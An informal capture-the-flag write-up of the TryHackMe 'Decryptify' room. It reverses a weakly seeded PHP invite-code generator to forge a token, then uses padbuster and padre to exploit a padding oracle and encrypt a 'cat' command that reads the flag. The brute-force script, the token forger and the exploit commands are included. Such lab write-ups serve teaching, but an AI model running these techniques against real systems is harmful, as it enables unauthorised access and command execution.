decriptify.md


THM really wants me to do this room... watch this then...

((note: this will be a very unprofessional writeup))

we do nmap, find http://target:1337/

we then gobuster it, find + investigate different things, but also the js folder, where we find api.js (yeah, believable)

we beautify it in cyberchef so its readable:

[cyberchef](https://gchq.github.io/CyberChef/#recipe=JavaScript_Beautify('%5C%5Ct','Auto',true,true)&input=ZnVuY3Rpb24gYihjLGQpe2NvbnN0IGU9YSgpO3JldHVybiBiPWZ1bmN0aW9uKGYsZyl7Zj1mLTB4MTY1O2xldCBoPWVbZl07cmV0dXJuIGg7fSxiKGMsZCk7fWNvbnN0IGo9YjtmdW5jdGlvbiBhKCl7Y29uc3Qgaz1bJzE2T1RZcU9yJywnODYxY1BWUk5KJywnNDc0QW5QUnd5JywnSDdnWTJ0Sjl3UXpENHJTMScsJzUyMjhkaWpvcHUnLCcyOTEzMUVEVVlxZCcsJzg3NTYzMTV0ampVS0InLCcxMjMyMDIwWU9LU2lRJywnNzA0MjY3MUdUTnRYRScsJzE1OTM2ODhVcXZCV3YnLCc5MDIwOWdnQ3B5WSddO2E9ZnVuY3Rpb24oKXtyZXR1cm4gazt9O3JldHVybiBhKCk7fShmdW5jdGlvbihkLGUpe2NvbnN0IGk9YixmPWQoKTt3aGlsZSghIVtdKXt0cnl7Y29uc3QgZz1wYXJzZUludChpKDB4MTZiKSkvMHgxKy1wYXJzZUludChpKDB4MTZmKSkvMHgyK3BhcnNlSW50KGkoMHgxNjcpKS8weDMqKHBhcnNlSW50KGkoMHgxNmEpKS8weDQpK3BhcnNlSW50KGkoMHgxNmMpKS8weDUrcGFyc2VJbnQoaSgweDE2OCkpLzB4NioocGFyc2VJbnQoaSgweDE2NSkpLzB4NykrLXBhcnNlSW50KGkoMHgxNjYpKS8weDgqKHBhcnNlSW50KGkoMHgxNmUpKS8weDkpK3BhcnNlSW50KGkoMHgxNmQpKS8weGE7aWYoZz09PWUpYnJlYWs7ZWxzZSBmWydwdXNoJ10oZlsnc2hpZnQnXSgpKTt9Y2F0Y2goaCl7ZlsncHVzaCddKGZbJ3NoaWZ0J10oKSk7fX19KGEsMHhlNDNmMCkpO2NvbnN0IGM9aigweDE2OSk7)

wtf is this doing?? Like yeah at the end it assigns c = j(361), so that's probably important

I use a random online js compiler, cause who cares and spend 5 minutes thinking about why js uses console.log for printing

anyways, the value of `c` at the end is "H7gY2tJ9wQzD4rS1", which allows us into the api at http://target:1337/api.php

we get access to token generation script (not js, but php)

```php
This function generates a invite_code against a user email.


// Token generation example
function calculate_seed_value($email, $constant_value) {
    $email_length = strlen($email);
    $email_hex = hexdec(substr($email, 0, 8));
    $seed_value = hexdec($email_length + $constant_value + $email_hex);

    return $seed_value;
}
     $seed_value = calculate_seed_value($email, $constant_value);
     mt_srand($seed_value);
     $random = mt_rand();
     $invite_code = base64_encode($random);
```

nice code, bro!

we're kinda missing $constant_value tho

previously, we found this "MTM0ODMzNzEyMg==", which is invalid

we found it  in these logs

```js (cause who cares, it looks good)
2025-01-23 14:32:56 - User POST to /index.php (Login attempt)
2025-01-23 14:33:01 - User POST to /index.php (Login attempt)
2025-01-23 14:33:05 - User GET /index.php (Login page access)
2025-01-23 14:33:15 - User POST to /index.php (Login attempt)
2025-01-23 14:34:20 - User POST to /index.php (Invite created, code: MTM0ODMzNzEyMg== for alpha@fake.thm)
2025-01-23 14:35:25 - User GET /index.php (Login page access)
2025-01-23 14:36:30 - User POST to /dashboard.php (User alpha@fake.thm deactivated)
2025-01-23 14:37:35 - User GET /login.php (Page not found)
2025-01-23 14:38:40 - User POST to /dashboard.php (New user created: hello@fake.thm)
```

it is kinda a UNIX timestamp (somewhere year 2012), which is weird.

but we could reverse the token generation, considering it was likely a valid token at some point

as we also have the email with it we can definitely reverse and find the constant value

the invalid invite code is base64 encoded "1348337122". If we look at the code, it is very likely that the constant value is a number.

I am not gonna act like I exactly know what mt_srand and mt_rand do, but luckily I don't have to, as we reuse most of the code.

php is much weirder than js ngl.

```php
<?php
function reverse_constant($email, $invite_code) {
    $email_length = strlen($email);
    $email_hex = hexdec(substr($email, 0, 8));
    $random_value = intval(1348337122);
    for ($constant_value = 0; $constant_value <= 123456789; $constant_value++) {
    	$seed_value = hexdec($email_length + $constant_value + $email_hex);
    	mt_srand($seed_value);
    	if (mt_rand() === $random_value) {
            return $constant_value;
        }
    }
    $fail = "did not find";
    return $fail;
}

$email = "alpha@fake.thm";
$invite_code = "MTM0ODMzNzEyMg==";

$constant_value = reverse_constant($email, $invite_code);
echo "Reversed Constant Value: " . $constant_value . PHP_EOL;
```

anyways, we got `99999` as the result

we now generate a token with the previous script (just added like 3 lines to the example)

```php
<?php
	
// Token generation example
function calculate_seed_value($email, $constant_value) {
    $email_length = strlen($email);
    $email_hex = hexdec(substr($email, 0, 8));
    $seed_value = hexdec($email_length + $constant_value + $email_hex);

    return $seed_value;
}
	$email = "hello@fake.thm";
	$seed_value = calculate_seed_value($email, 99999);
     	mt_srand($seed_value);
     	$random = mt_rand();
        $invite_code = base64_encode($random);
	print $invite_code
	
	?>
```

result is NDYxNTg5ODkx


they dont dissapoint and leave something in page source again

xnGdoV6OX4ZIaBO2eTdMs12YO79FqjBrfPPl62I/Tbk=

it looks like just base64 but nope.

```html
</strong> Decryptify</p>
        <form method="get">
            <input type="hidden" name="date" value="mvEG0n7Cl92ZEvsxvjx50YwHMEtY90d8RPKQUCt6c+0=">
        </form>
    </footer>
</body>
</html>
```

hidden GET param...  
so we kinda have to try f-ing (fiddling) with this parameter, don'ŧ we?

we can try it
 - empty,
 - include some injection (SQLi, XSS, PHP injection, ...), 
 - include encoded (base64) commands

there is a tool for this on kali: `padbuster`

we capture a request to get cookies and go to padbuster

I tried to get padre for ARM, but kali has preinstalled padbuster. Padre has much more normal syntax, here I had to get assistance by deepseek.

Padbuster is like 100x harder to make work then padre - padre does a lot of things automatically, you just put it on the target and go home...

padbuster is the worst tool I ever used. I spent over 30 minutes trying my best to make it work, but it was absolutely diabolical. The gist is making a magical string, that you then paste as the date parameter and it would "execute" the command encoded in the string.


Some snippets, which came close to working...

```
padbuster 'http://target:1337/dashboard.php?date=mvEG0n7Cl92ZEvsxvjx50YwHMEtY90d8RPKQUCt6c%2B0%3D' \
  'mvEG0n7Cl92ZEvsxvjx50YwHMEtY90d8RPKQUCt6c%2B0%3D' \
  8 \
  -cookies 'PHPSESSID=jilrsmb59birjlo0ju8m4f1k25; role=d057af5933d8acebfe290fe2bbd540e08a2a81a22eff55969a89a7dbe84fb98cd6cbda066ed79220eba70afb9b3d4e0d' \
  -encoding 0 \
  -error 'bad decrypt' \
  -usebody
```


-------------------------------------------------------
** Finished ***

[+] Decrypted value (ASCII): date +%Y

[+] Decrypted value (HEX): 64617465202B255908080808080808080808080808080808

[+] Decrypted value (Base64): ZGF0ZSArJVkICAgICAgICAgICAgICAgI

-------------------------------------------------------

this (Decrypted value (HEX)), we were supposed to give as the ciphertext for generation of the magic string (basically the same command, just -plaintext '<command>' -ciphertext '<Decrypted value (HEX)>'). It just did not work, the magic was not there...

### padre time

I tried all options possible, but the only one which actually works for an ARM64 kali in a VM is native compilation in go. I also for some reason had private DNS resolution, so I added google. Almost autoremoved most of my packages and 


`echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf`  
`go install github.com/glebarez/padre@latest`

now padre is at: $(go env GOPATH)/bin/padre

`echo 'export PATH=$PATH:$(go env GOPATH)/bin' >> ~/.zshrc`  
`source ~/.zshrc`

now padre is normally runnable

```
padre -u 'http://target:1337/dashboard.php?date=$' \
  -cookie 'PHPSESSID=jilrsmb59birjlo0ju8m4f1k25; role=d057af5933d8acebfe290fe2bbd540e08a2a81a22eff55969a89a7dbe84fb98cd6cbda066ed79220eba70afb9b3d4e0d' \
  -enc 'cat /home/ubuntu/flag.txt'
```

```
[i] padre is on duty
[i] using concurrency (http connections): 30
[+] successfully detected padding oracle
[+] detected block length: 8
[!] mode: encrypt
[1/1] uGp9ZwrSQwxvualIY4GgHD2944TT60XMvBMCM70cmQhmZ2ZlZ3JlaQ== 
```

padre works first try and we get the flag by visiting

`curl -s http://target:1337/dashboard.php?date=uGp9ZwrSQwxvualIY4GgHD2944TT60XMvBMCM70cmQhmZ2ZlZ3JlaQ==`

gg.

### final words

some tools are better than others. It is worth it to spend time installing the good tool, instead of trying to make work of an obviously disfunctional tool...
